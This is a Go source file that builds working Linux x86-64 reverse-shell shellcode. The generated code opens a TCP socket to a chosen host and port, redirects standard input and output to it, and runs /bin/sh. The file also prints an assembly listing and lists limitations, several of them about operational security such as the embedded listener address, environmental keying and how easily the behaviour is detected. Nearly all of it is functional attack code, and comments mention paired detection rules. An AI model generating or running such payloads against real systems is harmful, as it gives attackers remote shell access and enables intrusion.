package scgen

import (
	"fmt"
)

// Linux amd64 syscalls for the reverse-TCP stub, on top of execve/exit.
//
// THESE ARE NOT THE DARWIN NUMBERS, and that is the whole reason this is a
// separate file rather than a parameter. Darwin: socket 97, connect 98,
// dup2 90. Linux amd64: 41, 42, 33. A stub that reused one set on the other
// platform would call something arbitrary and fail in a way that looks like a
// network problem.
const (
	linuxAMD64SysDup2    = 33
	linuxAMD64SysSocket  = 41
	linuxAMD64SysConnect = 42
)

// linuxAMD64ReverseTCP builds
//
//	fd = socket(AF_INET, SOCK_STREAM, 0)
//	connect(fd, &sockaddr_in, 16)        ; and CHECKS it
//	dup2(fd, 0); dup2(fd, 1); dup2(fd, 2)
//	execve("/bin/sh", {"/bin/sh", NULL}, NULL)
//
// The descriptor is parked in rbx: the syscall instruction itself clobbers rcx
// and r11, and rax carries the return value, so rbx is the cheapest register
// that survives.
//
// TWO-PASS LAYOUT, as in the exec stub, because x86-64 instructions are
// variable-length and a RIP-relative displacement is measured from the END of
// its own instruction. Pass one emits with zero displacements to learn the
// length and where each LEA ends; pass two emits for real.
func linuxAMD64ReverseTCP(host string, port int) (Result, error) {
	sa, err := sockaddrIn(false, host, port)
	if err != nil {
		return Result{}, err
	}
	path := []byte("/bin/sh\x00")

	// build emits the whole stub. dSA/dPath are the RIP displacements; failJmp
	// is the JNZ displacement to the exit sequence. All three are zero on the
	// probing pass.
	build := func(dSA, dPath int32, failJmp int) ([]byte, [2]int, int, int, error) {
		var code []byte
		var leaEnds [2]int

		// fd = socket(AF_INET, SOCK_STREAM, 0)
		code = append(code, movImm32(regRDI, 2)...) // AF_INET
		code = append(code, movImm32(regRSI, 1)...) // SOCK_STREAM
		code = append(code, xorRegReg32(regRDX, regRDX)...)
		code = append(code, movImm32(regRAX, linuxAMD64SysSocket)...)
		code = append(code, syscallIns()...)
		code = append(code, movRegReg64(regRBX, regRAX)...) // park the fd

		// connect(fd, &sockaddr_in, 16)
		code = append(code, movRegReg64(regRDI, regRBX)...)
		code = append(code, leaRIP(regRSI, dSA)...)
		leaEnds[0] = len(code)
		code = append(code, movImm32(regRDX, 16)...)
		code = append(code, movImm32(regRAX, linuxAMD64SysConnect)...)
		code = append(code, syscallIns()...)

		// CHECK IT. A failing connect returns -errno in rax; success returns 0.
		code = append(code, testRegReg64(regRAX)...)
		jmp, err := jnzRel8(failJmp)
		if err != nil {
			return nil, leaEnds, 0, 0, err
		}
		code = append(code, jmp...)
		afterJmp := len(code)

		// dup2(fd, 0), dup2(fd, 1), dup2(fd, 2)
		for i := 0; i < 3; i++ {
			code = append(code, movRegReg64(regRDI, regRBX)...)
			if i == 0 {
				code = append(code, xorRegReg32(regRSI, regRSI)...)
			} else {
				code = append(code, movImm32(regRSI, uint32(i))...)
			}
			code = append(code, movImm32(regRAX, linuxAMD64SysDup2)...)
			code = append(code, syscallIns()...)
		}

		// execve("/bin/sh", {path, NULL}, NULL)
		code = append(code, leaRIP(regRDI, dPath)...)
		leaEnds[1] = len(code)
		code = append(code, pushImm8(0)...)     // argv[1] = NULL
		code = append(code, pushReg(regRDI)...) // argv[0] = path
		code = append(code, movRegReg64(regRSI, regRSP)...)
		code = append(code, xorRegReg32(regRDX, regRDX)...)
		code = append(code, movImm32(regRAX, linuxAMD64SysExecve)...)
		code = append(code, syscallIns()...)

		failAt := len(code)
		// The failure path, and the JNZ above branches here.
		code = append(code, movImm32(regRDI, 1)...)
		code = append(code, movImm32(regRAX, linuxAMD64SysExit)...)
		code = append(code, syscallIns()...)

		return code, leaEnds, afterJmp, failAt, nil
	}

	// Pass one: lengths only. The JNZ displacement is itself part of the
	// length, but jnzRel8 always emits two bytes, so the probe is exact.
	probe, _, afterJmp, failAt, err := build(0, 0, 0)
	if err != nil {
		return Result{}, err
	}
	codeLen := len(probe)
	offSA := codeLen
	offPath := offSA + len(sa)
	failJmp := failAt - afterJmp

	code, leaEnds, _, _, err := build(0, 0, failJmp)
	if err != nil {
		return Result{}, err
	}
	if len(code) != codeLen {
		return Result{}, fmt.Errorf("scgen: the two passes disagree on length (%d vs %d)",
			len(code), codeLen)
	}
	// Now the displacements, measured from the END of each LEA.
	code, leaEnds, _, _, err = build(int32(offSA-leaEnds[0]), int32(offPath-leaEnds[1]), failJmp)
	if err != nil {
		return Result{}, err
	}
	if len(code) != codeLen {
		return Result{}, fmt.Errorf("scgen: emitting with real displacements changed the length "+
			"from %d to %d", codeLen, len(code))
	}

	out := append([]byte{}, code...)
	out = append(out, sa...)
	out = append(out, path...)

	// RESOLVE THE DISPLACEMENTS BACK, because an off-by-a-few here points the
	// payload at its own code and executes a sockaddr.
	for i, want := range []int{offSA, offPath} {
		if got := leaEnds[i] + int(int32(uint32(out[leaEnds[i]-4])|uint32(out[leaEnds[i]-3])<<8|
			uint32(out[leaEnds[i]-2])<<16|uint32(out[leaEnds[i]-1])<<24)); got != want {
			return Result{}, fmt.Errorf("scgen: LEA %d resolves to offset %d, not %d", i, got, want)
		}
	}

	listing := []string{
		"mov  edi, 2             ; AF_INET",
		"mov  esi, 1             ; SOCK_STREAM",
		"xor  edx, edx",
		fmt.Sprintf("mov  eax, %d            ; SYS_socket", linuxAMD64SysSocket),
		"syscall",
		"mov  rbx, rax           ; park the fd (syscall clobbers rcx/r11, rax is the result)",
		"mov  rdi, rbx",
		fmt.Sprintf("lea  rsi, [rip+%d]      ; &sockaddr_in at +%d", offSA-leaEnds[0], offSA),
		"mov  edx, 16            ; sizeof(struct sockaddr_in)",
		fmt.Sprintf("mov  eax, %d            ; SYS_connect", linuxAMD64SysConnect),
		"syscall",
		"test rax, rax           ; connect() failed?",
		fmt.Sprintf("jnz  +%d                ; → exit, do NOT spawn a shell", failJmp),
		"mov rdi,rbx ; xor esi,esi ; mov eax,33 ; syscall   ; dup2(fd, 0)",
		"mov rdi,rbx ; mov esi,1   ; mov eax,33 ; syscall   ; dup2(fd, 1)",
		"mov rdi,rbx ; mov esi,2   ; mov eax,33 ; syscall   ; dup2(fd, 2)",
		fmt.Sprintf("lea  rdi, [rip+%d]      ; \"/bin/sh\" at +%d", offPath-leaEnds[1], offPath),
		"push 0                  ; argv[1] = NULL",
		"push rdi                ; argv[0] = path",
		"mov  rsi, rsp           ; argv",
		"xor  edx, edx           ; envp = NULL",
		fmt.Sprintf("mov  eax, %d            ; SYS_execve", linuxAMD64SysExecve),
		"syscall",
		"mov  edi, 1             ; only reached on failure",
		fmt.Sprintf("mov  eax, %d            ; SYS_exit", linuxAMD64SysExit),
		"syscall",
		fmt.Sprintf("+%d: sockaddr_in for %s:%d  (% x)", offSA, host, port, sa),
		fmt.Sprintf("+%d: \"/bin/sh\"", offPath),
	}

	return Result{
		Code:    out,
		Listing: listing,
		RestGaps: []string{
			"ONE CONNECT, NO RETRY. connect()'s return value IS checked, so with nothing " +
				"listening the payload exits 1 without spawning a shell — tested. But there is " +
				"no sleep, no retry and no jitter: a timer in a stub this size is where " +
				"correctness goes to die.",
			"CLEARTEXT. A raw shell on a socket: no TLS, no encryption, no authentication of " +
				"the listener. Anything on the path reads the session, and whoever reaches the " +
				"port first gets the shell.",
			"THE LISTENER ADDRESS IS IN THE BYTES — four bytes of IPv4 and two of port in " +
				"network order. Recovering the artefact recovers the infrastructure. " +
				"Environmental keying is the answer and it is a separate stage.",
			"IPv4 ONLY. AF_INET6 needs a 28-byte sockaddr_in6 and a different socket() family; " +
				"not generated here rather than quietly substituted.",
			"THE SYSCALL NUMBERS ARE amd64's. Linux numbers syscalls PER ARCHITECTURE: socket " +
				"is 41 here and 198 on arm64, and arm64 has no dup2 at all. This stub is not a " +
				"renumbered version of the arm64 one and vice versa.",
			"IT SPAWNS A SHELL WITH STDIO ON A SOCKET. A fresh process, an outbound connection " +
				"and /bin/sh with no arguments is one of the most reliably detected behaviours " +
				"there is — see the paired rules.",
			"NO NULL-FREE FORM. The sockaddr and the mov-immediates contain zero bytes by " +
				"construction, so this cannot go down a path that stops at a NUL. Bad bytes are " +
				"REPORTED, never removed.",
			"NO FORK. execve replaces the calling process, so a loader does not survive to " +
				"clean up or report back.",
		},
	}, nil
}
